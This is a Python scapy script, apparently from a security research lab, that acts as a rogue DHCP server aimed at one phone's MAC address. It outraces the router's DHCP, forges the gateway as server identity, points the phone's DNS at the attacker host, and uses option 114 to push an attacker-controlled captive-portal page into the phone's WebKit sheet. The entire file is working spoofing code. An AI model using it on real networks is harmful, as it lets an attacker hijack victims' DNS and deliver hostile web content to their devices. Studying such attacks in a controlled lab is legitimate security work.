"""Phone-only DHCP responder for the captive-assessment race.

The phone's DISCOVER asks for option 114 (Captive Portal URL). The router's
DHCP was measured taking ~1 s to offer; a user-space OFFER arrives in ms.
If the phone accepts it, two things happen:
  * DNS is set to this host -> every lookup resolves here, portal_rig answers
    HTTP and redirects to /portal (WebSheet + WebKit surface).
  * option 114 points directly at http://192.168.8.166/portal, so the Captive
    Network Assistant can open the sheet without any DNS at all.

Only the phone's MAC is answered. Lease is 120 s so the router's DNS is
restored on the normal renewal; no NAK, no interface changes.

Usage:
    python dhcp_captive_offer.py --duration 180
Evidence:
    lab/logs/dhcp-<stamp>.jsonl
"""
from __future__ import annotations

import argparse
import json
import pathlib
import threading
import time

from scapy.all import (BOOTP, DHCP, DNS, Ether, IP, UDP, get_if_hwaddr,
                       sendp, sniff)

ROOT = pathlib.Path(__file__).resolve().parents[2]
PHONE_MAC = "<WIFI_ADDRESS>"
PHONE_IP = "192.168.8.102"
GW_IP = "192.168.8.1"
OUR_IP = "192.168.8.166"
OUR_MAC = get_if_hwaddr("Ethernet")
PORTAL = f"http://{OUR_IP}/portal"

LOCK = threading.Lock()
LOG_PATH: pathlib.Path | None = None


def log(obj: dict) -> None:
    obj = {"t": round(time.time(), 3), **obj}
    line = json.dumps(obj, ensure_ascii=False)
    with LOCK:
        print(line, flush=True)
        if LOG_PATH is not None:
            with LOG_PATH.open("a", encoding="utf-8") as fh:
                fh.write(line + "\n")


def opts_of(pkt) -> dict:
    out: dict = {}
    try:
        for item in pkt[DHCP].options:
            if isinstance(item, tuple) and len(item) == 2:
                k, v = item
                if isinstance(v, bytes):
                    v = v.decode("latin-1", "replace")
                out[str(k)] = v
    except Exception:
        pass
    return out


def reply(pkt, mtype: str, yiaddr: str) -> None:
    bootp = pkt[BOOTP]
    opts = opts_of(pkt)
    req = opts.get("requested_addr") or yiaddr
    dhcp_opts = [
        ("message-type", mtype),
        ("server_id", GW_IP),
        ("lease_time", 120),
        ("subnet_mask", "255.255.255.0"),
        ("router", GW_IP),
        ("name_server", OUR_IP),
        ("domain", "lan"),
        ("captive-portal", PORTAL),
        ("renewal_time", 60),
        ("rebinding_time", 100),
        "end",
    ]
    resp = (Ether(src=OUR_MAC, dst="ff:ff:ff:ff:ff:ff") /
            IP(src=GW_IP, dst="255.255.255.255") /
            UDP(sport=67, dport=68) /
            BOOTP(op=2, xid=bootp.xid, yiaddr=req, siaddr=GW_IP,
                  giaddr="0.0.0.0", chaddr=pkt[Ether].src) /
            DHCP(options=dhcp_opts))
    for _ in range(3):
        sendp(resp, verbose=False)
    log({"ev": f"sent_{mtype}", "xid": hex(bootp.xid), "yiaddr": req,
         "dns": OUR_IP, "option114": PORTAL})


def handle(pkt) -> None:
    if DHCP not in pkt or Ether not in pkt or pkt[Ether].src != PHONE_MAC:
        return
    opts = opts_of(pkt)
    mtype = opts.get("message-type")
    log({"ev": "rx", "xid": hex(pkt[BOOTP].xid), "opts": opts})
    if mtype in (1, "discover"):
        reply(pkt, "offer", PHONE_IP)
    elif mtype in (3, "request"):
        reply(pkt, "ack", PHONE_IP)


def main() -> int:
    global LOG_PATH
    ap = argparse.ArgumentParser()
    ap.add_argument("--duration", type=int, default=180)
    ap.add_argument("--stamp", default=time.strftime("%Y%m%d-%H%M%S"))
    args = ap.parse_args()
    (ROOT / "lab" / "logs").mkdir(parents=True, exist_ok=True)
    LOG_PATH = ROOT / "lab" / "logs" / f"dhcp-{args.stamp}.jsonl"
    log({"ev": "start", "phone": PHONE_MAC, "dns": OUR_IP,
         "option114": PORTAL, "duration": args.duration})
    try:
        sniff(filter="udp and (port 67 or port 68)", prn=handle,
              store=False, timeout=args.duration)
    except KeyboardInterrupt:
        pass
    log({"ev": "done"})
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
